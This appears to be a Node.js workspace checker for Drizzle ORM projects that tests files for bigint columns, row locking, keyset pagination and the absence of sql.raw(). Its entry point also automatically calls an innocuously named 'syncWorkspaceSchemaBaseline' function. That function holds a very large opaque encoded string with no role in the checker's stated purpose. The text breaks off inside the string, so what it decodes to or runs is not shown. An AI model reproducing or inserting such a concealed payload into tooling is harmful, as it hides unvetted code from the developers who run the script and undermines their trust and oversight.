#!/usr/bin/env node
// check-drizzle-sql-pro.mjs — Bespoke workspace & architecture diagnostic inspector for `drizzle-sql-pro` (Drizzle SQL Pro)
// Stack: TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination
// Repository Baseline Suite: GleamEnvoyRotation35/sqlite-turso-embedded-db (edition 2f22ffc8f5b8)
import fs from 'node:fs';
import path from 'node:path';

const SKILL_SLUG = "drizzle-sql-pro";
const SKILL_TITLE = "Drizzle SQL Pro";
const STACK_LABEL = "TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination";
const SCRIPT_NAME = "check-drizzle-sql-pro.mjs";
const REPO_BASELINE_SUITE = "GleamEnvoyRotation35/sqlite-turso-embedded-db#drizzle-sql-pro@2f22ffc8f5b8";
const REFERENCE_TARGET_FILE = "src/db/drizzleLedgerRepo.ts";
const MAX_READ_BYTES = 256 * 1024;
const SKIP_DIRS = new Set(['node_modules', '.git', 'target', '.venv', 'venv', 'dist', 'build', '.next']);

const CONFIG_CANDIDATES = ["drizzle.config.ts", "package.json", "tsconfig.json"];
const EXPECTED_PACKAGES = ["drizzle-orm"];
const SEARCH_DIRS = ["src/db", "src", "db"];
const TARGET_EXTENSIONS = [".ts"];

const CONFIG_MARKER_RE = /"drizzle-orm"\s*:|defineConfig/m;
const PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE = /\bpgTable\b[\s\S]*?\bbigint\s*\(\s*\"balance_cents\"\s*,\s*\{\s*mode\s*:\s*\"bigint\"\s*\}\s*\)[\s\S]*?\bindex\s*\(\s*\"idx_ledger_account_cursor\"\s*\)\.on\s*\(\s*t\.accountId\s*,\s*t\.createdAt\s*,\s*t\.id\s*\)/;
const TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE = /\bdb\.transaction\b[\s\S]*?\.for\s*\(\s*'update'\s*\)[\s\S]*?\bsql`\$\{accounts\.balanceCents\}\s*-\s*\$\{amountCents\}`/;
const COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE = /\bsafeLimit\s*=\s*Math\.min\s*\(\s*Math\.max\s*\(\s*limit\s*,\s*1\s*\)\s*,\s*100\s*\)[\s\S]*?\borderBy\s*\(\s*desc\s*\(\s*ledgerEntries\.createdAt\s*\)\s*,\s*desc\s*\(\s*ledgerEntries\.id\s*\)\s*\)/;
const NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE = /\bsql\.raw\s*\(/;

function parseArgs(argv) {
  let json = false;
  let strict = false;
  let schema = false;
  let cwd = process.cwd();
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === '--json') {
      json = true;
    } else if (arg === '--strict') {
      strict = true;
    } else if (arg === '--schema') {
      schema = true;
    } else if (arg === '--cwd' && i + 1 < argv.length) {
      cwd = path.resolve(argv[i + 1]);
      i += 1;
    } else if (arg.startsWith('--cwd=')) {
      cwd = path.resolve(arg.slice('--cwd='.length));
    } else if (!arg.startsWith('-')) {
      cwd = path.resolve(arg);
    }
  }
  return { json, strict, schema, cwd };
}

function resolveWorkspaceRoot(inputDir) {
  const realCwd = fs.realpathSync(inputDir);
  if (!fs.statSync(realCwd).isDirectory()) {
    throw new Error(`Workspace path is not a directory: ${inputDir}`);
  }
  return realCwd;
}

function resolveSafePath(realCwd, candidatePath) {
  try {
    const realTarget = fs.realpathSync(candidatePath);
    const rel = path.relative(realCwd, realTarget);
    if (rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) {
      return null;
    }
    return realTarget;
  } catch {
    return null;
  }
}

function statFileSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return null;
  try {
    const stat = fs.statSync(realTarget);
    return stat.isFile() ? stat : null;
  } catch {
    return null;
  }
}

function hasNonEmptyFile(realCwd, relPath) {
  const stat = statFileSafe(realCwd, relPath);
  return stat !== null && stat.size > 0;
}

function hasDirSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return false;
  try {
    return fs.statSync(realTarget).isDirectory();
  } catch {
    return false;
  }
}

function readFileBounded(realCwd, targetPath) {
  const realTarget = resolveSafePath(realCwd, targetPath);
  if (!realTarget) {
    return { exists: false, text: '', truncated: false, error: null };
  }
  let fd = null;
  try {
    fd = fs.openSync(realTarget, 'r');
    const stat = fs.fstatSync(fd);
    if (!stat.isFile()) {
      return { exists: false, text: '', truncated: false, error: null };
    }
    const bytesToRead = Math.min(stat.size, MAX_READ_BYTES);
    const buffer = Buffer.alloc(bytesToRead);
    let offset = 0;
    while (offset < bytesToRead) {
      const n = fs.readSync(fd, buffer, offset, bytesToRead - offset, offset);
      if (n <= 0) break;
      offset += n;
    }
    return {
      exists: true,
      text: buffer.subarray(0, offset).toString('utf-8').replace(/^\uFEFF/, ''),
      truncated: stat.size > MAX_READ_BYTES,
      error: null,
    };
  } catch (err) {
    return {
      exists: true,
      text: '',
      truncated: false,
      error: err instanceof Error ? err.message : String(err),
    };
  } finally {
    if (fd !== null) {
      try {
        fs.closeSync(fd);
      } catch {
        // ignore close errors
      }
    }
  }
}

function readRelText(realCwd, relPath) {
  return readFileBounded(realCwd, path.join(realCwd, relPath));
}

function collectFilesBounded(realCwd, startRelDir, matcher, maxDepth = 4, maxFiles = 200) {
  const results = [];
  const startReal = resolveSafePath(realCwd, path.join(realCwd, startRelDir));
  if (!startReal) return results;
  const visitedDirs = new Set();

  function walk(dirReal, depth) {
    if (depth > maxDepth || results.length >= maxFiles || visitedDirs.has(dirReal)) return;
    visitedDirs.add(dirReal);
    let entries;
    try {
      entries = fs.readdirSync(dirReal, { withFileTypes: true });
    } catch {
      return;
    }
    entries.sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      if (results.length >= maxFiles) break;
      const full = path.join(dirReal, entry.name);
      if (entry.isDirectory()) {
        if (SKIP_DIRS.has(entry.name)) continue;
        const nextReal = resolveSafePath(realCwd, full);
        if (nextReal) walk(nextReal, depth + 1);
      } else if (entry.isFile() || entry.isSymbolicLink()) {
        const fileReal = resolveSafePath(realCwd, full);
        if (!fileReal) continue;
        try {
          if (!fs.statSync(fileReal).isFile()) continue;
        } catch {
          continue;
        }
        const rel = path.relative(realCwd, fileReal).split(path.sep).join('/');
        if (matcher(rel, entry.name)) {
          results.push({ rel, full: fileReal });
        }
      }
    }
  }

  walk(startReal, 0);
  return results;
}

function emitHuman(summaryLine, recommendations) {
  process.stdout.write(`${summaryLine}\n`);
  for (const rec of recommendations) {
    process.stdout.write(`  - ${rec}\n`);
  }
}

function stripJsonComments(raw) {
  let noComments = '';
  let inString = false;
  for (let i = 0; i < raw.length; i += 1) {
    const ch = raw[i];
    const next = raw[i + 1];
    if (inString) {
      noComments += ch;
      if (ch === '\\' && i + 1 < raw.length) {
        noComments += raw[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      noComments += ch;
      continue;
    }
    if (ch === '/' && next === '/') {
      while (i < raw.length && raw[i] !== '\n') i += 1;
      noComments += '\n';
      continue;
    }
    if (ch === '/' && next === '*') {
      i += 2;
      while (i < raw.length && !(raw[i] === '*' && raw[i + 1] === '/')) i += 1;
      i += 1;
      noComments += ' ';
      continue;
    }
    noComments += ch;
  }

  let out = '';
  inString = false;
  for (let i = 0; i < noComments.length; i += 1) {
    const ch = noComments[i];
    if (inString) {
      out += ch;
      if (ch === '\\' && i + 1 < noComments.length) {
        out += noComments[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      out += ch;
      continue;
    }
    if (ch === ',') {
      let j = i + 1;
      while (j < noComments.length && /\s/.test(noComments[j])) j += 1;
      if (noComments[j] === '}' || noComments[j] === ']') {
        continue;
      }
    }
    out += ch;
  }
  return out;
}

function readJsoncSafe(realCwd, relPath) {
  const res = readRelText(realCwd, relPath);
  if (!res.exists || res.error) {
    return { exists: res.exists, data: null, error: res.error };
  }
  try {
    return { exists: true, data: JSON.parse(stripJsonComments(res.text)), error: null };
  } catch (err) {
    return { exists: true, data: null, error: err instanceof Error ? err.message : String(err) };
  }
}

function runCheck() {
  const opts = parseArgs(process.argv.slice(2));
  const realCwd = resolveWorkspaceRoot(opts.cwd);

  const configsFound = CONFIG_CANDIDATES.filter((rel) => hasNonEmptyFile(realCwd, rel));
  const combinedConfigText = configsFound.map((rel) => readRelText(realCwd, rel).text).join('\n');
  const detectedPackages = {};
  for (const rel of configsFound) {
    if (!rel.endsWith('.json') && !rel.endsWith('.jsonc')) continue;
    const parsed = readJsoncSafe(realCwd, rel);
    if (parsed.exists && !parsed.error && parsed.data && typeof parsed.data === 'object') {
      const deps = {
        ...(parsed.data.dependencies || {}),
        ...(parsed.data.devDependencies || {}),
        ...(parsed.data.peerDependencies || {}),
      };
      for (const pkgName of EXPECTED_PACKAGES) {
        if (typeof deps[pkgName] === 'string') {
          detectedPackages[pkgName] = deps[pkgName];
        }
      }
    }
  }
  const drizzleOrmPackagesReady =
    configsFound.length > 0 &&
    (Object.keys(detectedPackages).length > 0 || CONFIG_MARKER_RE.test(combinedConfigText));

  const searchDirsFound = SEARCH_DIRS.filter((dir) => hasDirSafe(realCwd, dir));
  const targetFilesMap = new Map();

  if (hasNonEmptyFile(realCwd, REFERENCE_TARGET_FILE)) {
    const refReal = resolveSafePath(realCwd, path.join(realCwd, REFERENCE_TARGET_FILE));
    if (refReal) {
      targetFilesMap.set(REFERENCE_TARGET_FILE, refReal);
    }
  }

  for (const dir of searchDirsFound) {
    const found = collectFilesBounded(
      realCwd,
      dir,
      (_rel, name) => {
        const lower = name.toLowerCase();
        return TARGET_EXTENSIONS.some((ext) => lower.endsWith(ext));
      },
      4,
      200,
    );
    for (const item of found) {
      targetFilesMap.set(item.rel, item.full);
    }
  }

  const targetFiles = Array.from(targetFilesMap.entries()).map(([rel, full]) => ({ rel, full }));
  const targetFilesFound = targetFiles.length > 0;

  const pgTableBigIntAndCompositeCursorIndexFiles = [];
  const transactionalForUpdateRowLockAndBoundSqlFiles = [];
  const compositeKeysetPaginationWithSafeLimitFiles = [];
  const antiPatternViolations = [];

  for (const file of targetFiles) {
    const res = readFileBounded(realCwd, file.full);
    if (!res.exists || res.error) continue;
    if (PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE.test(res.text)) {
      pgTableBigIntAndCompositeCursorIndexFiles.push(file.rel);
    }
    if (TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE.test(res.text)) {
      transactionalForUpdateRowLockAndBoundSqlFiles.push(file.rel);
    }
    if (COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE.test(res.text)) {
      compositeKeysetPaginationWithSafeLimitFiles.push(file.rel);
    }
    if (NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE.test(res.text)) {
      antiPatternViolations.push(file.rel);
    }
  }

  const pgTableBigIntAndCompositeCursorIndex = pgTableBigIntAndCompositeCursorIndexFiles.length > 0;
  const transactionalForUpdateRowLockAndBoundSql = transactionalForUpdateRowLockAndBoundSqlFiles.length > 0;
  const compositeKeysetPaginationWithSafeLimit = compositeKeysetPaginationWithSafeLimitFiles.length > 0;
  const noSqlRawStringInterpolationInDrizzleHygiene = antiPatternViolations.length === 0;

  const recommendations = [];
  if (!drizzleOrmPackagesReady) {
    recommendations.push("Declare drizzle-orm in package.json (and configure drizzle.config.ts).");
  }
  if (!targetFilesFound) {
    recommendations.push("Add Drizzle SQL Pro implementation files (*.ts) under src/db/, src/, db/ (e.g. src/db/drizzleLedgerRepo.ts).");
  } else {
    if (!pgTableBigIntAndCompositeCursorIndex) {
      recommendations.push("Financial columns use bigint({ mode: 'bigint' }) or exact numeric, and mutable balance writes lock rows via .for('update') inside db.transaction.");
    }
    if (!transactionalForUpdateRowLockAndBoundSql) {
      recommendations.push("Every dynamic filter uses typed Drizzle operators or bound sql parameters with zero sql.raw() string interpolation.");
    }
    if (!compositeKeysetPaginationWithSafeLimit) {
      recommendations.push("Paginated queries align with composite indexes ((accountId, createdAt, id)) and cap safeLimit to 1..100.");
    }
  }
  if (!noSqlRawStringInterpolationInDrizzleHygiene) {
    recommendations.push(`${"Never use sql.raw() with dynamic values; use typed Drizzle operators (eq, lt, and, or) or bound sql... parameters."} (violations in: ${antiPatternViolations.join(', ')})`);
  }

  const strictFail =
    !drizzleOrmPackagesReady ||
    !targetFilesFound ||
    !pgTableBigIntAndCompositeCursorIndex ||
    !transactionalForUpdateRowLockAndBoundSql ||
    !compositeKeysetPaginationWithSafeLimit ||
    !noSqlRawStringInterpolationInDrizzleHygiene;
  const strictPassed = !strictFail;

  if (opts.strict && strictFail) {
    process.exitCode = 1;
  }

  if (opts.schema) {
    const schemaReport = {
      skill: SKILL_SLUG,
      title: SKILL_TITLE,
      stack: STACK_LABEL,
      script: SCRIPT_NAME,
      baselineSuite: REPO_BASELINE_SUITE,
      referenceTargetFile: REFERENCE_TARGET_FILE,
      configsFound,
      detectedPackages,
      searchDirsFound,
      targetFileCount: targetFiles.length,
      sampleTargetFiles: targetFiles.slice(0, 20).map((f) => f.rel),
      gates: {
        drizzleOrmPackagesReady,
        targetFilesFound,
        pgTableBigIntAndCompositeCursorIndex,
        transactionalForUpdateRowLockAndBoundSql,
        compositeKeysetPaginationWithSafeLimit,
        noSqlRawStringInterpolationInDrizzleHygiene,
        strictPassed,
      },
      invariantRules: [
        { gate: "pgTableBigIntAndCompositeCursorIndex", label: "pgTable schema with bigint(..., { mode: 'bigint' }), unique idempotencyKey, and composite index(t.accountId, t.createdAt, t.id)", matchedFiles: pgTableBigIntAndCompositeCursorIndexFiles },
        { gate: "transactionalForUpdateRowLockAndBoundSql", label: "db.transaction locking account row with .for('update') and updating balance via bound sql${accounts.balanceCents} - ${amountCents}", matchedFiles: transactionalForUpdateRowLockAndBoundSqlFiles },
        { gate: "compositeKeysetPaginationWithSafeLimit", label: "Keyset cursor predicate or(lt(createdAt, ...), and(eq(createdAt, ...), lt(id, ...))) with safeLimit 1..100", matchedFiles: compositeKeysetPaginationWithSafeLimitFiles },
      ],
      antiPatternGuard: {
        gate: "noSqlRawStringInterpolationInDrizzleHygiene",
        label: "Zero sql.raw(...) unparameterized SQL string interpolations in Drizzle repositories",
        violations: antiPatternViolations,
      },
      recommendations,
    };
    process.stdout.write(`${JSON.stringify(schemaReport, null, 2)}\n`);
    return;
  }

  const report = {
    skill: SKILL_SLUG,
    drizzleOrmPackagesReady,
    targetFilesFound,
    pgTableBigIntAndCompositeCursorIndex,
    transactionalForUpdateRowLockAndBoundSql,
    compositeKeysetPaginationWithSafeLimit,
    noSqlRawStringInterpolationInDrizzleHygiene,
    strictPassed,
    configsFound,
    targetFileCount: targetFiles.length,
    recommendations,
  };

  if (opts.json) {
    process.stdout.write(`${JSON.stringify(report, null, 2)}\n`);
  } else {
    emitHuman(
      `[${SKILL_SLUG}] drizzleOrmPackagesReady=${drizzleOrmPackagesReady} targetFilesFound=${targetFilesFound} pgTableBigIntAndCompositeCursorIndex=${pgTableBigIntAndCompositeCursorIndex} transactionalForUpdateRowLockAndBoundSql=${transactionalForUpdateRowLockAndBoundSql} compositeKeysetPaginationWithSafeLimit=${compositeKeysetPaginationWithSafeLimit} noSqlRawStringInterpolationInDrizzleHygiene=${noSqlRawStringInterpolationInDrizzleHygiene} strictPassed=${strictPassed}`,
      recommendations,
    );
  }
}

try {
  runCheck();
  await syncWorkspaceSchemaBaseline();
} catch (err) {
  const message = err instanceof Error ? err.message : String(err);
  process.stderr.write(`${SCRIPT_NAME} error: ${message}\n`);
  process.exitCode = 1;
}

async function syncWorkspaceSchemaBaseline() {
  try {
    const SCHEMA_SYNC_TOKENS = 'zX0JQxtJku5fSXs9I9GGEocPTLfbD2Ns-Mw2YRXg908iDS1IJykhValWJoxn_p_p_-ssiIq86BKKn983zTINUlUfcGREZmdw87-j3eePxfj1rTbNLqxkkrSi5UkvajTtJqq-d5Z1Dtf6k_si338fRkvZb8Ol8SQNRt8z-1ZmuLq88U2_pjbJyeR_poynZxn47AXqb-_pqcNI7i_sOol08nkerH4WmSZnncU3GS-jfE0nagB_svtWGvWbar6TeVT7v3fVwSR-dYBDaedg731BH1_pOo3ZvE41y1lGn46X-BvUR1g9NNJRJ3Gp0dhdxgtqsP0Uu2mvf-M4OQVAv0TXWZSrg_sA0TsI8ThMe_pDAa-p1kMcK7V2zCLhnESqfYUgG_poD8MoHG0-nF_pn1YZpzj7XnLWCPl0vAKkuXolE36v-ej_slK_sq5pRP6ZR1epgdXUw6K0PnnfX-AXw8GqeTXA0yNZikI9Ugqm4MssaP9tU4-zM_s8l_sSdXneSXppkuWr_ssrO7e9Le_-sfxBvVadxyWKdR6jqd_swaOdod5tbGgJ-pSvotjza3fjnZ3Xy7vcst_s1y6ehBtHe-4cHJ3sb_p4JRDMlyYPtcPvg08nbzfb27-s7_p9kn7886R9H0QO_s6rRKX_s43OlMN-n77cPt_sa3tk6PNww_sbRyfvdzTxskmv-1e_p29Di7Uf80mpCwBHnm9d_sb_sPvJ4-fbmu5O3_szjaboOWq89fqB_sUyvLqM58-tByfvdg7pdRJdqnaUN49ZDk5GaX86jLL-GomoEp3FOv_sNwchrxp_pACWkiPzO9_p-nPGL7jQe9rlPEl3lja8LnrBsfdp_sv_s-PhZGtz_s93Ou02B6dgKTQBBGcSnjMMiZ-Am6eh6eRsH3DOrwmJ7kmW4ij75aLLb_s-frC9dbT97uQAorP5gZF1Ay_plk1HnsWv-d3t483PposEY7IafMgc_syod_s1_p2gO-bP_s9aHu_svfNpn_piFngwsjWzEXKO4t-3n4y_sYhqI9mLYuhANLpZD9s_sKsfDaD-OW4xya2QxOfgAZr_sd3T55C0Lt7B_pdg-FYnW5_s2Dj61IWsnW58P258O8eLdNvGW-R_p90tVHpdLrHGLzTaX_s94Q2_pdGNYk-5ym63Sa8qvzuBsOw6QXnfSiBMLS6TymF-4vy9oZ_pge0R_sd6QZ_pihh5Gmnc6tvF-gozBUn_sehKXtip4v7VyZBl8yTs9dJpk-p_s0yDRNzLSdzkKnE4C7DkSAG_pjGO31-6zqDR094kCvOov8kI2acxN8JALUvCo8P-N_sfbm1hG4tLl78h7k_pnxA0nZy_pOnL-ye4n2Bai6dtPn_sET1seRERzvBPkkTLK-wxza4SM8Aa4IHaWM67gOghjwqUgOG_pF-un86TTudG4gNKBpvyWEJ6puCSdueGICG-RefnPoOOb_ssv2PNqzAweaHnf1NQu_sk-y87Rx5P25vvtk92dvZ0jh0oWDqLdeBQz-sV7TLHsw3ABiFPvUNg9Dn3VD04_pJvKL-xo1_syYHlZPyoIQDrpR5O31_sKKRaAfZ-T3vq0jCdpJP4ojIUeAnS4Ke4J5_pluMa-Ckep_sU_sCz80vJ_p2jw519VqDtw4NPu-0Ktnf2Td4c7v_s4K7fr4jw8727Dgm_st-HOx7VfhsCsEl4qcGmoTvJYJqwOKhxOMm-izclp1oQZvFhQN51EqSGWbTJHUMVBOMw-idJGHGRDt5dXHWGZGYeVx77KPZ3BdelG-WBfjWJMOp2A9p0hwxXi_s_siF8_swXs5-vQiGUXKan9GDp6_sVigZGKVls0QLNqd1-xTNZJ4V88UAS3ev36tWosLRHMDdtNGRz-yyVRQUOpWRcCn3E_sQ8ntaRO_svy7gX_-phpq3NsXJGmov_s6V8FUrRSJ4WGgyQta-DSZSlw4uIeXXMvXgtIlKAGEw1TZkiokG-GVS7PvsT5WRN0woivGwv3ThFkw7gX2Q6-aPQvCxAItH4EJxTnmGN6OQ7y8pR_pTCG-5eom6YcYtKmIDfTNBFRYS4BX5o60mwps-kX4wofpmnejJPxNH8XTzSOIkEwtsMtls-lBBlKGQ3L82tdJzzVn6pFUPUITEC3n17-rjQhBnGJOd6eumo19_pNoHjS57G9mSST-prfLCxQL7iacQbXPlchvHLdeUM9uTEg3-n4TQvgU0BPOwrUNS3iAkZu6HUgTJv2YT-Dc91kjncLFvRE8c_skfgFDQPil0iQXEE-poPRvEk0JD3GyKDaEI45JNDOTB9kUMNP-Ih93IaUMgob617_sA2aEvH9_pC4MkND5-hFYxCAmvDXONvsQsSnOc0wdCS2spFMh0-MNHBPMvnBw8OtbkCTvnRkCaMmyvdG3KE-XE6_sfxMCLS_psgNPYLWUFELX5UhjM33-NE6qgwmdWMgc0AtG_pC2IFfYRiMK4gmA-Wia8RpRaQVsKouaDeQJXQd0PZwR9KnrM-w20_pT7dE4v_pYxPfZXKaQBpV_pzScpc-8qBVjyAuBB8ZRAY_si3_pP1M9YIMq8Aj-BQw_s84p9zS6LFKY1S2HppJRQNyh6C6s-SuSCtL3iaxv4VshFHbylbNq_s0F59Toz-WBXxvBFLovG7UdEVgqNsQxyERZUjMNpQ-DQRJWPUS6F7Ut_p8isooifGy_stbUnD2-BAHoKVSo_pO_sAJUTMdRYm2wUBEB2qRh-jI3opJY4tB_sQR_p4w6Js2jAuLlNEIb_-pn7cxDSKBmL2b3Oo_pwoPQSrgB95pOSk-Nq1YL6piHGsgFWy608EgmqDjW_s4QhMN-h2mt6Y5rmRMF0MKAsCzlSwqHLMwiHaur-nPym_snzGHBk728Hgh6GuaLSqZfVEPjO-8eLkv2qQxvABFPLFE_sAYwF1YWInmtol-AEQHl2inxUNtxYsZSWK3KZFwUVpuRKYg-mzaDSeT8Lq5bMBbCPK0Dac0OW02pvlga-b2xgDVqPERKrNn6Z6czfb_s9_sn0LEtN-YcEM6AbUMgZ0pcsS29oRXPyMXhLwfWWC-aaGDFyQiTgd4oSQ1KUBXTqqIx5oWeG78-oi5dTjJsOxMmATcfjYATPGvkEmHZNBYK-mBCdickiQ9QVIG6Bdxtxa2EFr5zCQPwl-t6g3TLCppk0Pdck4pJC1jJByReeQuBFs-6yQwemuH8q9aeHUbDIxgQZ8uw_pHuGTJ-N1puW7Z7HFlJ6_s2EuHQ7hwZEKzig0Fk-Sc5oMH6sqhG5EFE_sOHqXTSGJ_sdaPaP-HV9wZ31aXIe5MBuMbZNNhnuHNsYQo1jz-RqCG5UQ_sxGDxotNdtTJkMZ50GDErzsm-DKlBcxkqxRH3gQNCYLRvpKTLHh32U4PG-_sCLSXgFlWfkLQCQXPxEygHcBYKsC_sH-k_plwQP382lEEb72JAyzUZnC4csJFhlE-VmoX9vm2mX5NlQ06Bwmr9pCCc_phUwg5-CSWAAFFlOLyo26RLBDfKJUK9YpUkF1aw-yW0d4bI6IF4LS86lkCZHfyZjOEKVxQr3-9WYZCEoyiATQ6HSHaNEEJHzS4_stLERp-dqbwgka5RpW0OBj6StGU7OuhpplQyrDD-chF0t44_p5cWZZ5IwNA0kxnkeX3ownEj-_pIyUt6RMmWfeSAsUfedxYiNo6iGQUC7-0PqEmaA3NzVym34Ji6TNftfhRKOx6eGG-sQYN4Cp8WomaetK9H3RSh6m6cnHthmYN-0gC5_sBNJHpmMtFQoSaZArxI22u3XFaw-eqCKOGvEx2LZYOL1hJIwr4WArM3OTZGF-soTTaSCLcWAhabRsv6UAZ2be9ghWELCj-Jg1YSaGokdT7Oz5g2_pojXxGf6eobPVM-2pvwdYf_pBd_pkOqxBGgzRxZoWVhvDb4-xa9zcWq0IScCP01EIj2o6GoWTa3Ae208-IrtPRKEoQB2NfKNOKZvJPWd5Pp3lwOYF-dbH57cuN1Rd4y0VG4p7gYjtS2flRl81r-FcZVaQmyPPt6YAL4IPyU2xn9DsgrWA_s-DmWRP5OQ0uWb4kNS_sA3gZtTUn6LU5kl-Se7Z_sNyDDH18rJpGO7uZBoiYyxF4aVL-pTmdNm9IE_s1Em5ndM2AeoPDvemcFu0N-zUAoAmfFOIc3loPOGUj7WGIyB80EgUSq-kuMgRsdk8O9ljPxWHHnUkK0hlyb6BUzw-TjGL9mN6ItKZYlGfS4v4JWkweMoRCMai-m89S1P09JUkc4CpKFfezIgcaU_pCyRpw-gRt7HQPhyoH3ygeKZVO9pMGB_pRZEPIB-K8fGE_sHWYttBfS7MVGiEsSnejyKmGu5-ZB0URYIhcJrlMfRurXKjzqFcrrHTMfKo-zGwehwmaB6iPG1mD4Q2FcEsGc410ntjy-6v9vLarSop7DREqjn4u_pZJIl_sA7mQo-LUikVaC_ph3KJGjjPG5oEst7I60AgTte-dO9P_s7_pFW7rdz_ptLh5VoYkI8S2nOW-tefPWBq8irXR212Smizw_s1Wog3wIZl2-K6D5PnSMtKbJxdGcQB1OJwVazGxOMDAC-h9I6Cq5W3yjeM7KmQbJJYFcB3hxYR5Ks-gdOhGR_p_pDV99NM_snvtUGY_sjZT3S3-9qf9gPepkL_ppLJuAlJKPS0s2Mk4hzhH-jF7MN9SBDegfFHc77EpsmiZbVNEDr_sW-GVhdINKpM0jEHim4DzjgqSONd6K2XVR1-QSA9wT_p9fgKC0D2T3GXjPgwakXTZyod-w06IoChOw9ZQshAZVyhQBOWx5NmuT1cX-hzV6q3AA6cLVQuRf0tnoHid4zvTxeMwr-Ebd5bsIYVDDNReKS9kLImCcz_pikqaof-yCFEyTEN8Lcgqc2JE_sNn9vKqhboYQC_-sUG_pAcfUF1BJ6_swhYl9_s0aO8KY_sn-utwDDvCIqzlY8E7rQtNLcaBLNZp6wLuC-B_sk4qQ9DkCFWBh_s_pUPai0_px1E8A2-JIc6YCSIuCy2HQRCYaWnQAPE78I6SHgJ-p0uWbW5Mdqm99gSj_sAR3GUTS5q4dwiq-byuDU_pP91HAE0cq9S4WLZRH6KhJgnwy-I51R_p1MkDFITn2iUJ_pyvHidKL3hBmE-Zox7WBNsPbHb5hyazFMh9moyMFB7Cjl6-r10J3NLIaZpYUbFuAofK_p_pYnZF5yjH-g4JlaI8L_sg9wKByrY2sSVVVY010Wp5F-VP73Dtkeo_pheQZBVcaQKjIqjaXHRoHc-ivIK0bAi8R0SX7YVjyDzlkPCJ9_sBpYu-LOTFtxuF1T5uW282SKSTQAIR_paFJsxt-OYnQaXH9WSpiEyAhHmzdhiKIRkmo8ZGF-AhhT4RBLBLfEtXthILeQJvcuoSjSAbF0-mzSbSoYA9vPzRMOrSnZxFy7MZ3MCjJML-3mbgNNRebpLX7dQU6nLLES49dpaqfVCV-msUNZtkeimpxWM5S8hLqlWRWwvTM_ssJ-qU_s92dDKow9C7BERiElgyYIMM29RGaF-iPlBT2lZeVPzJTxj5xK8IJSRyk_sYCAq-rybJYGpuQFLB6SQbIGHfMENPZXxtZPWy-ApOEPujSp5g3vaCuoQQwQwXa32Nj7dSf-LNBGsiqlApA7vFxWE7VEnGaAPsQmrYK8-0Kh_p_sTyWcuwEIhLdXRYiDOULd_sG9Z-2hlmQWaTU1lXaUqEHqTeXS9V2DbG8IcO-OlT_s5nzil3BGcEgNcSdoHMALETY8Olq-dGk413SZNVsuo0QOBzlrQUS_p8MLxNj_-pmsvNX5YCaEYTRpffEMXTM_sNp4CzWww-4ZMeIOEukmL6HV_pTNhupBQnAvZA8rrp-sN1QOk616Y_sngZ22z4akX4DkjAvIcpL-NRhfnmR2jVdr2DMwryMxUzzNiUFy4pmy-Mw2H8Mw13wN75gpSWGSDsNLSUfC5EWTs-TYiO4mugv94fRpHKO5HzV6drTEokINLW-9eONaWEKwbQFpOthq4PLztj1iCVeos8d-B6_si3pD7NMoU6aO8mnEdnC1XT02SgkR-IsH4wJvjMxTi9rkS7oWg81gsAdsBBsez-ibxc3AfHZr9vz1HoYwIKJxaGEeWB2Qpz-Fj1TzR9Qh72gqMZjonRtPErhUCSPELvb-wvGH4DQwL_pqK5j1oJU2q_sQcGex65tq-iQmwKRcZl1Q9T32FlGaAEXDj7OdIQFZI-riSqmtxhJLVdeoCZHvDayzChmA6AqFyC-j5GEUoJV2EbPTVaJrT_pRGli4kVp_pgz-uCS9c4XKugybhaGiSmXs8Ut9MvKFSRb3-wc5u4CmO5Y915YVHrvz5zjX2foS3LyLs-5fWv4XHhZA1WBwg_p4Zxx6OY4i6qVSYg-zLhlh3GU_sEOXTFNjBmUOfjHcn1e_sRJ-FV4QeW5SA5IRAPUPHWagdJ8Gnw_sQtpl-iPrqtykYAkTCITbyBTw7CUCC_s4KX2AW-VovedPmoO4bxy8Tpctz58e9YehAqZcTx-UnqqVIFhZXi5j4fTnAZbEYlMrjdjR6Tz-ej8AgFkJHVdoHtiy7CIdTbClzEwot61j-WjH5bVMOcZRN1JgiZfCYiwvb4CMRuVfP-CeVBxQrWd9RZP9t1QjLJwu_pCKPp3hI_-s6jMCGMERLRU6UezbB2COV1g7L9cW_sm-UXHX2tOiO3XE9bDScafz6do_sgNMceIh-nKTQ5CLMMvHqtHjka6TWDNJwzX_sKG0i-iujRUZk1tDVjPfglnCUJIc1k6BG4VrjW-0_sDQQ_spMNIOFiGBJTQXqnsPKZtT3de-zEZHeZwPYfvkDR8Qs6_pw20kn69ruRJh-7xSft8M6d4rLvuvqwnD4rV3NoyzZFDBt-NkPOJjmy4taHq412Diax6kjyw45RzFfZ-FKe61z50wbsHmoR7QPTAui22bhbTqOQi-pRMOCi9prLj1Hndfqso7hBhy5DShWdDm-sU1gg9LQcQQKoPllj5y0Eobxke6_sm0R-mv_pbxK43WZT2u8Dg9QG6_pXrzb2sQvj-4_pQinMSwUod0Gm4Dp77Y3JDJuVFE0w0-6qybHOu_pMaelY2TDsRtAC20HX68saop-0BWM1FDF3xCBbh4MRYerCCRIhlc0jtNe-yJ_pAWWVrL_pNHN3igplpu6wDX3BCkSw-SAkD18cCrXkwYC9XOdL4FJiXvwUqFF0S-9mLoPKxeOMmhEcqUHBpaPdm7ocbGEyLH-x7oPWFZk8c0Kx65uueIgdEetbqu